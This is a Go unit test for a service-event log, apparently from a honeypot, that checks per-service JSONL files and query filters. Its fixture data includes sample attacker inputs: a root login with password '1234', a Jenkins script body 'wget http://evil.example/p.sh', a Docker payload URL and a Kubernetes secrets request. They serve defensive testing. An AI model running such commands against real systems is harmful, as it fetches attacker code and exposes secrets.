package servicelog

import (
	"os"
	"path/filepath"
	"testing"
)

func TestWriteSeparateFilesAndQuery(t *testing.T) {
	dir := t.TempDir()
	l, err := Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	events := []Event{
		{Time: 100, Service: "ssh", RemoteIP: "1.1.1.1", Method: "password", Path: "root", Body: "1234"},
		{Time: 200, Service: "ollama", RemoteIP: "2.2.2.2", Method: "GET", Path: "/api/tags"},
		{Time: 300, Service: "docker", RemoteIP: "3.3.3.3", Method: "POST", Path: "/containers/create", Body: "http://evil.example/x"},
		{Time: 400, Service: "jenkins", RemoteIP: "4.4.4.4", Method: "POST", Path: "/script", Body: "wget http://evil.example/p.sh"},
		{Time: 500, Service: "kubernetes", RemoteIP: "5.5.5.5", Method: "GET", Path: "/api/v1/secrets"},
	}
	for _, ev := range events {
		if err := l.Write(ev); err != nil {
			t.Fatal(err)
		}
	}
	for _, svc := range []string{"ssh", "ollama", "docker", "jenkins", "kubernetes"} {
		if _, err := os.Stat(filepath.Join(dir, svc+".jsonl")); err != nil {
			t.Fatalf("missing %s log: %v", svc, err)
		}
	}

	all, err := l.Query(Filter{}) // default limit 500, all services
	if err != nil {
		t.Fatal(err)
	}
	if len(all) != 5 || all[0].Time != 500 || all[4].Time != 100 {
		t.Fatalf("all = %+v", all)
	}

	only, err := l.Query(Filter{Service: "ollama"})
	if err != nil {
		t.Fatal(err)
	}
	if len(only) != 1 || only[0].RemoteIP != "2.2.2.2" {
		t.Fatalf("ollama = %+v", only)
	}

	byIP, _ := l.Query(Filter{IP: "3.3."})
	if len(byIP) != 1 || byIP[0].Service != "docker" {
		t.Fatalf("ip = %+v", byIP)
	}

	byQ, _ := l.Query(Filter{Q: "EVIL.EXAMPLE"})
	if len(byQ) != 2 {
		t.Fatalf("q = %+v", byQ)
	}

	byDate, _ := l.Query(Filter{From: 200, To: 400})
	if len(byDate) != 3 || byDate[0].Time != 400 || byDate[2].Time != 200 {
		t.Fatalf("date = %+v", byDate)
	}

	limited, _ := l.Query(Filter{Limit: 2})
	if len(limited) != 2 || limited[0].Time != 500 || limited[1].Time != 400 {
		t.Fatalf("limit = %+v", limited)
	}
}
